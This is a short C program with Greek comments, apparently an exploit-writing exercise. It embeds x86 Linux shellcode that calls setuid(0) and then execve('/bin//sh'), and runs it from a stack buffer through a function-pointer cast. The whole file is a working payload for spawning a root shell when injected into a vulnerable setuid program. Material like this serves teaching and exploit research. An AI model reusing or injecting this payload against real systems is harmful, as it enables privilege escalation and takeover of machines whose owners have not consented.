#include <stdlib.h>
#include <stdio.h>
#include <string.h>

const char code[] =
	
	//Εισαγωγή του setuid(0);
	
	"\x31\xc0"
	"\x31\xdb"
	"\xb0\xd5"
	"\xcd\x80"

	//Αρχικός κώδικας του shellcode
	
	"\x31\xc0"
	"\x50"
	"\x68""//sh"
	"\x68""/bin"
	"\x89\xe3"
	"\x50"
	"\x53"
	"\x89\xe1"
	"\x99"
	"\xb0\x0b"
	"\xcd\x80"
;

int main(int argc, char **arcv)
{
	char buf[sizeof(code)];
	strcpy(buf, code);
	((void(*)( ))buf)( );
}